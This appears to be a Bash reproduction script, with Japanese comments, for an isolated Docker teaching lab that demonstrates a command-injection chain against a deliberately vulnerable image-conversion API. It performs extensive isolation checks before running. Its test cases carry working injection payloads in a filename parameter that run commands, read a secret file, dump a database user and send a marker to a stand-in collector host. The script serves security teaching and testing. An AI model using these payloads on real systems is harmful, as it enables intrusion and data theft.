#!/usr/bin/env bash
# main（脆弱性のある構成）で、公表された構造（変換処理でのコマンド実行 →
# 到達可能なデータベースの読み取り → 外部サーバーへの送信）を教材の中で再現して確かめる。
# 送信先はすべてローカル（127.0.0.1 と、ラボの中の collector）だけ。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

# 途中で止まったときは、どの失敗でも終了コードを 1 にそろえる
TMP_BODY=""
on_exit() {
  local rc=$?
  [ -z "$TMP_BODY" ] || rm -f "$TMP_BODY"
  if [ "$rc" -ne 0 ]; then
    [ "$rc" -eq 1 ] || echo "ERROR: 予期しない失敗で停止しました（終了コード ${rc}）" >&2
    exit 1
  fi
}
trap on_exit EXIT

fail() { echo "ASSERTION FAILED: $*" >&2; exit 1; }

# どのフォルダから呼ばれても、このリポジトリの Compose プロジェクトを対象にする
cd "$(dirname "${BASH_SOURCE[0]}")/.."
[ -f docker-compose.yml ] || fail "docker-compose.yml が見つかりません（$(pwd)）"

for c in curl python3 docker; do
  command -v "$c" >/dev/null 2>&1 || { echo "ERROR: ${c} が見つかりません" >&2; exit 1; }
done
docker compose version >/dev/null 2>&1 || { echo "ERROR: docker compose（v2）が使えません" >&2; exit 1; }

API_PORT="${LAB_API_PORT:-18100}"
COLLECTOR_PORT="${LAB_COLLECTOR_PORT:-18101}"
for p in "$API_PORT" "$COLLECTOR_PORT"; do
  case "$p" in
    ''|*[!0-9]*) echo "ERROR: ポート番号は数字で指定してください（LAB_API_PORT / LAB_COLLECTOR_PORT）: ${p}" >&2; exit 1 ;;
  esac
  if [ "$p" -lt 1 ] || [ "$p" -gt 65535 ]; then
    echo "ERROR: ポート番号は 1〜65535 で指定してください: ${p}" >&2; exit 1
  fi
done

BASE="http://127.0.0.1:${API_PORT}"
COLLECTOR="http://127.0.0.1:${COLLECTOR_PORT}"
LAB_ID="lab-cmdi-local"
# -q：利用者の curl 設定ファイルを読まない／--noproxy：プロキシ設定があってもローカルへ直接つなぐ
CURL=(curl -q -sS --noproxy '*' --connect-timeout 2 --max-time 20)
TMP_BODY="$(mktemp)"

# ---------------------------------------------------------------------------
# [P] 事前確認：攻撃を流す前に、相手がこのフォルダの環境であることと、
# 教材の安全のための分離が効いていることを確かめる
# （main の api はリクエスト1つで任意のコマンドを実行できるため、分離が弱い環境では動かさない）
# 起動前の確認は scripts/preflight.sh で行う。ここでは起動したあとの実際のコンテナとネットワークを見る
# ---------------------------------------------------------------------------
echo "=== [P] 事前確認（対象の識別・Docker Engine の版・公開ポート・マウントとホストとの分離・api の分離・コンテナの鮮度） ==="
PROJECT="$(docker compose config --format json 2>/dev/null | python3 -c 'import json,sys; print(json.load(sys.stdin).get("name") or "")')" \
  || fail "docker compose config を実行できません"
[ -n "$PROJECT" ] || fail "Compose のプロジェクト名を読み取れません"
echo "PROJECT:${PROJECT}"

# このフォルダの Compose プロジェクトで4つのサービスが動いていること
RUNNING="$(docker compose ps --status running --services)" || fail "docker compose ps を実行できません"
for s in gateway api db collector; do
  printf '%s\n' "$RUNNING" | grep -qx "$s" \
    || fail "サービス ${s} が動いていません。このフォルダで ./scripts/preflight.sh のあと docker compose up -d --build を実行してください"
done

# 動いているコンテナが、このフォルダから、今の docker-compose.yml の設定で作られたものであること
# （同じプロジェクト名の別の複製や、設定を変えたのに作り直していない古いコンテナを相手にしないため）
HERE="$(pwd -P)"
HASHES="$(docker compose config --hash '*' 2>/dev/null)" || fail "docker compose config --hash を実行できません"
for s in gateway api db collector; do
  CID="$(docker compose ps -q "$s")"
  [ -n "$CID" ] || fail "サービス ${s} のコンテナが見つかりません"
  WD="$(docker inspect -f '{{index .Config.Labels "com.docker.compose.project.working_dir"}}' "$CID")"
  WD_REAL="$( (cd "$WD" 2>/dev/null && pwd -P) || printf '%s' "$WD")"
  [ "$WD_REAL" = "$HERE" ] \
    || fail "サービス ${s} のコンテナは別のフォルダ（${WD}）から起動されています。そのフォルダで docker compose down -v を実行してから、このフォルダで起動し直してください"
  HASH="$(docker inspect -f '{{index .Config.Labels "com.docker.compose.config-hash"}}' "$CID")"
  WANT="$(printf '%s\n' "$HASHES" | awk -v s="$s" '$1 == s { print $2 }')"
  [ -n "$WANT" ] && [ "$HASH" = "$WANT" ] \
    || fail "サービス ${s} のコンテナが docker-compose.yml の今の設定と違います（設定を変えたあと作り直していません）。docker compose down -v のあと起動し直してください"
done
echo "TARGET:${PROJECT} working_dir=${HERE} config_hash=match"

# ここから先で分離が効いていないと分かったら、このフォルダの環境を止めてから終了する
safety_fail() {
  echo "ASSERTION FAILED: $*" >&2
  echo "安全のため、このフォルダの Compose プロジェクト ${PROJECT} を停止します（docker compose stop）" >&2
  docker compose stop >/dev/null 2>&1 \
    || echo "停止できませんでした。docker compose -p ${PROJECT} down -v を実行してください" >&2
  exit 1
}

# Docker Engine 28.0.0 以降であること（gateway_mode isolated が使え、127.0.0.1 バインドが他端末から届かない版）
ENGINE="$(docker version -f '{{.Server.Version}}' 2>/dev/null)" || fail "Docker Engine に接続できません"
ENGINE_MAJOR="${ENGINE%%.*}"
case "$ENGINE_MAJOR" in
  ''|*[!0-9]*) safety_fail "Docker Engine の版を読み取れません（${ENGINE}）" ;;
esac
[ "$ENGINE_MAJOR" -ge 28 ] || safety_fail "Docker Engine ${ENGINE} では動かせません（28.0.0 以降が必要です。README を確認してください）"
echo "DOCKER_ENGINE:${ENGINE}"

# 検査で使うポートが、このフォルダの Compose プロジェクトが 127.0.0.1 に公開しているポートであること
# （別の複製やほかのサービスを相手に再現しないため）
PUBLISHED_API="$(docker compose port gateway 80)" || fail "gateway の公開ポートを調べられません"
PUBLISHED_COLLECTOR="$(docker compose port collector 9000)" || fail "collector の公開ポートを調べられません"
[ "$PUBLISHED_API" = "127.0.0.1:${API_PORT}" ] \
  || fail "gateway の公開先（${PUBLISHED_API}）が 127.0.0.1:${API_PORT} ではありません（LAB_API_PORT を確かめてください）"
[ "$PUBLISHED_COLLECTOR" = "127.0.0.1:${COLLECTOR_PORT}" ] \
  || fail "collector の公開先（${PUBLISHED_COLLECTOR}）が 127.0.0.1:${COLLECTOR_PORT} ではありません（LAB_COLLECTOR_PORT を確かめてください）"
# どのコンテナも 127.0.0.1 以外のアドレスにポートを公開していないこと
for s in gateway api db collector; do
  CID="$(docker compose ps -q "$s")"
  [ -n "$CID" ] || fail "サービス ${s} のコンテナが見つかりません"
  BINDS="$(docker inspect -f '{{range $p, $c := .NetworkSettings.Ports}}{{range $c}}{{.HostIp}}:{{.HostPort}} {{end}}{{end}}' "$CID")"
  for b in $BINDS; do
    case "$b" in
      127.0.0.1:*) ;;
      *) safety_fail "サービス ${s} が 127.0.0.1 以外（${b}）にポートを公開しています" ;;
    esac
  done
  echo "PUBLISHED_PORTS:${s} ${BINDS:-none}"
done

# どのコンテナも、マウントはこのフォルダの中のファイルの読み取り専用 bind だけで（ホストのフォルダ・Docker の
# ソケット・ボリュームを読み書きさせない）、特権・デバイス・追加の権限・ホストの名前空間を使っていないこと
for s in gateway api db collector; do
  CID="$(docker compose ps -q "$s")"
  [ -n "$CID" ] || fail "サービス ${s} のコンテナが見つかりません"
  MOUNTS="$(docker inspect -f '{{range .Mounts}}{{.Type}}|{{.RW}}|{{.Source}}{{"\n"}}{{end}}' "$CID")" \
    || safety_fail "サービス ${s} のマウントを調べられません"
  while IFS='|' read -r mtype mrw msrc; do
    [ -n "$mtype" ] || continue
    [ "$mtype" = "bind" ] || safety_fail "サービス ${s} に ${mtype} のマウント（${msrc}）があります（この教材で使うのは読み取り専用の bind だけです）"
    [ "$mrw" = "false" ] || safety_fail "サービス ${s} が ${msrc} を書き込み可能でマウントしています"
    SRC_REAL="$(python3 -c 'import os,sys; print(os.path.realpath(sys.argv[1]))' "$msrc")"
    case "$SRC_REAL" in
      "$HERE"/*) ;;
      *) safety_fail "サービス ${s} がこのフォルダの外のファイル（${msrc}）をマウントしています" ;;
    esac
  done <<EOF
${MOUNTS}
EOF
  HC="$(docker inspect -f '{{json .HostConfig}}' "$CID")" || safety_fail "サービス ${s} の設定を調べられません"
  WHY="$(python3 - "$HC" <<'PY'
import json, sys
try:
    hc = json.loads(sys.argv[1])
except Exception:
    print("設定を読めません")
    sys.exit(1)
bad = []
if hc.get("Privileged"):
    bad.append("Privileged")
for k in ("Devices", "DeviceCgroupRules", "CapAdd", "VolumesFrom"):
    if hc.get(k):
        bad.append(f"{k}={hc.get(k)}")
for k in ("NetworkMode", "PidMode", "IpcMode", "UTSMode", "UsernsMode", "CgroupnsMode"):
    v = str(hc.get(k) or "")
    if v == "host" or v.startswith("container:"):
        bad.append(f"{k}={v}")
for o in hc.get("SecurityOpt") or []:
    if "unconfined" in str(o) or str(o).replace("=", ":") == "label:disable":
        bad.append(f"SecurityOpt={o}")
print(", ".join(bad))
sys.exit(1 if bad else 0)
PY
)" || safety_fail "サービス ${s} に、ホストとの分離を弱める設定があります（${WHY}）"
  echo "MOUNTS_AND_HOSTCONFIG:${s} ok"
done

# api が参加しているネットワークは、すべて internal で、ホスト側にアドレスを持たないこと
# （古い Engine などで gateway_mode isolated が効いていないと、api からホスト自身のサービスへ届く）
API_CID="$(docker compose ps -q api)"
API_NETS="$(docker inspect -f '{{range $k, $v := .NetworkSettings.Networks}}{{$k}} {{end}}' "$API_CID")"
[ -n "${API_NETS// /}" ] || safety_fail "api のネットワークを調べられません"
for net in $API_NETS; do
  INTERNAL="$(docker network inspect -f '{{.Internal}}' "$net")" || safety_fail "ネットワーク ${net} を調べられません"
  GW="$(docker network inspect -f '{{range .IPAM.Config}}{{.Gateway}} {{end}}' "$net")" || safety_fail "ネットワーク ${net} を調べられません"
  GW="${GW// /}"
  echo "API_NETWORK:${net} internal=${INTERNAL} host_side_address=${GW:-none}"
  [ "$INTERNAL" = "true" ] || safety_fail "api が internal ではないネットワーク ${net} に参加しています（外向きの経路があるため再現を止めます）"
  [ -z "$GW" ] || safety_fail "ネットワーク ${net} がホスト側にアドレス（${GW}）を持っています（gateway_mode isolated が効いていないため再現を止めます）"
done

# 動いているコンテナが、手元のファイルより後に作られていること
# （db/init.sql や app/ を書き換えたのにコンテナを作り直していないと、古い構成を相手に検査してしまう）
# $1=サービス名  $2...=そのサービスが使うフォルダ
check_fresh() {
  local svc="$1" cid created
  shift
  cid="$(docker compose ps -q "$svc")"
  [ -n "$cid" ] || fail "サービス ${svc} のコンテナが見つかりません"
  created="$(docker inspect -f '{{.Created}}' "$cid")" || fail "サービス ${svc} の作成時刻を調べられません"
  python3 - "$svc" "$created" "$@" <<'PY' || fail "サービス ${svc} のコンテナが、手元のファイルの変更より前に作られています。docker compose down -v のあと docker compose up -d --build で作り直してください"
import datetime, os, re, sys
svc, created, dirs = sys.argv[1], sys.argv[2].strip(), sys.argv[3:]
m = re.fullmatch(r"(\d{4})-(\d\d)-(\d\d)T(\d\d):(\d\d):(\d\d)(?:\.(\d+))?(Z|[+-]\d\d:\d\d)", created)
if not m:
    print(f"作成時刻を読めません: {created}", file=sys.stderr)
    sys.exit(1)
y, mo, d, h, mi, s, frac, tz = m.groups()
off = datetime.timedelta(0) if tz == "Z" else (1 if tz[0] == "+" else -1) * datetime.timedelta(hours=int(tz[1:3]), minutes=int(tz[4:6]))
dt = datetime.datetime(int(y), int(mo), int(d), int(h), int(mi), int(s),
                       int(((frac or "") + "000000")[:6]), tzinfo=datetime.timezone(off))
created_ts = dt.timestamp()
stale = []
for top in dirs:
    for root, subdirs, files in os.walk(top):
        subdirs[:] = [x for x in subdirs if x != "__pycache__"]
        for name in files:
            if name.endswith(".pyc"):
                continue
            path = os.path.join(root, name)
            # 時計の小さなずれを見込んで2秒の余裕を持たせる
            if os.path.getmtime(path) > created_ts + 2:
                stale.append(path)
for path in stale:
    print(f"STALE: {path} はコンテナ（{svc}）の作成より後に変更されています", file=sys.stderr)
if stale:
    sys.exit(1)
print(f"FRESH:{svc} created={created}")
PY
}
check_fresh api app
check_fresh db db
check_fresh gateway gateway
check_fresh collector collector
echo ""

# $1=JSONファイル  $2=キー  $3=期待する値（一致しなければ終了コード 1）
json_field_is() {
  python3 - "$1" "$2" "$3" <<'PY'
import json, sys
try:
    data = json.load(open(sys.argv[1], encoding="utf-8"))
except Exception:
    sys.exit(1)
sys.exit(0 if isinstance(data, dict) and data.get(sys.argv[2]) == sys.argv[3] else 1)
PY
}

# $1=URL  $2=表示名。200 と、このラボの目印（lab）が返るまで、およそ30秒待つ
# （1回の確認は2秒まで、確認の間は1秒。30秒を過ぎたら次の確認はしない）
wait_for_lab() {
  local url="$1" name="$2" code deadline=$((SECONDS + 30))
  while :; do
    # curl 自体が成功し（終了コード 0）、かつ HTTP 200 のときだけ中身を見る
    if code="$("${CURL[@]}" --max-time 2 -o "$TMP_BODY" -w '%{http_code}' "$url" 2>/dev/null)" && [ "$code" = "200" ]; then
      if json_field_is "$TMP_BODY" lab "$LAB_ID"; then
        return 0
      fi
      echo "ERROR: ${url} はこのラボではない別のサービスが応答しています。ポートの指定を確かめてください" >&2
      exit 1
    fi
    [ "$SECONDS" -lt "$deadline" ] || break
    sleep 1
  done
  echo "ERROR: ${name} の準備が30秒以内にできませんでした（${url}）。docker compose ps と docker compose logs を確かめてください" >&2
  exit 1
}

echo "=== [0] Readiness check (${BASE}/ready, ${COLLECTOR}/health) ==="
wait_for_lab "${BASE}/ready" "変換サーバー"
echo "READY: HTTP 200 $(cat "$TMP_BODY")"
wait_for_lab "${COLLECTOR}/health" "collector"
echo "COLLECTOR: HTTP 200"
echo ""

# $1=表示名  $2=filename（攻撃の文字列を含む）  $3=期待する HTTP 状態  $4=判定の種類
assert_case() {
  local label="$1" filename="$2" expected="$3" mode="$4"
  local code
  code="$("${CURL[@]}" -o "$TMP_BODY" -w '%{http_code}' -G "${BASE}/api/v1/convert" \
    --data-urlencode "filename=${filename}" --data-urlencode "format=webp")"
  echo "=== ${label} ==="
  cat "$TMP_BODY"; echo ""
  echo "HTTP_STATUS:${code}"
  if [ "$code" != "$expected" ]; then
    fail "${label}: expected HTTP ${expected}, got ${code}"
  fi
  python3 - "$TMP_BODY" "$mode" <<'PY' || fail "${label}: 応答の中身が期待と違います"
import json, sys
try:
    data = json.load(open(sys.argv[1], encoding="utf-8"))
except Exception as e:
    print(f"JSON として読めません: {e}", file=sys.stderr)
    sys.exit(1)
mode = sys.argv[2]
log = data.get("log", "") if isinstance(data, dict) else ""
if mode == "normal":
    ok = "converted photo.png to webp" in log
elif mode == "rce":
    # $((1000+337)) がシェルで評価されたときだけ 1337 が現れる（送った文字列がそのまま返ったのではない）
    ok = "CMDi-1337" in log
elif mode == "fileread":
    ok = "LAB-CANARY-CMDI-ONLY-FOR-LOCAL-TEST" in log
elif mode == "dbleak":
    ok = "DBLEAK=山田 太郎" in log
else:
    ok = False
if not ok:
    print(f"期待した印がありません（mode={mode}）: {data}", file=sys.stderr)
    sys.exit(1)
PY
  echo ""
}

assert_case "[1] 正常な変換リクエスト" \
  "photo.png" "200" "normal"

assert_case "[2] コマンドインジェクション（任意コマンドの実行）" \
  'photo.png; echo CMDi-$((1000+337))' "200" "rce"

assert_case "[3] コマンドインジェクションでサーバー上のファイルを読む" \
  'photo.png; cat /app/lab_secret.txt' "200" "fileread"

assert_case "[4] 到達可能なデータベースに接続してユーザー情報を読み取る" \
  "photo.png; python3 -c \"import os,psycopg;c=psycopg.connect(os.environ['DATABASE_URL']);cur=c.cursor();cur.execute('SELECT display_name FROM users ORDER BY id LIMIT 1');print('DBLEAK='+cur.fetchone()[0])\"" \
  "200" "dbleak"

echo "=== [5] コマンドインジェクションで外部サーバー役(collector)へ送信する ==="
# 実行ごとに違う印を使う（前回の実行で残った印で合格にしない）
MARKER="LAB-SENT-$(date +%s)-$$"
CODE="$("${CURL[@]}" -o "$TMP_BODY" -w '%{http_code}' -G "${BASE}/api/v1/convert" \
  --data-urlencode "filename=photo.png; python3 -c \"import urllib.request as u;u.urlopen('http://collector:9000/collect?m=${MARKER}',timeout=5)\"" \
  --data-urlencode "format=webp")"
echo "HTTP_STATUS:${CODE}"
[ "$CODE" = "200" ] || fail "[5]: expected HTTP 200, got ${CODE}"
ARRIVED=0
for _ in 1 2 3 4 5; do
  CODE="$("${CURL[@]}" -o "$TMP_BODY" -w '%{http_code}' "${COLLECTOR}/received")"
  [ "$CODE" = "200" ] || fail "[5]: collector の /received が HTTP ${CODE}"
  if python3 - "$TMP_BODY" "$MARKER" <<'PY'
import json, sys
try:
    data = json.load(open(sys.argv[1], encoding="utf-8"))
except Exception:
    sys.exit(1)
sys.exit(0 if sys.argv[2] in (data.get("markers") or []) else 1)
PY
  then ARRIVED=1; break; fi
  sleep 1
done
echo "SENT_MARKER:${MARKER}"
[ "$ARRIVED" = "1" ] || fail "[5]: 今回の印 ${MARKER} が collector に届いていません"
echo "COLLECTOR_RECEIVED:${MARKER}"
echo ""

echo "ALL REPRODUCTION CHECKS PASSED"
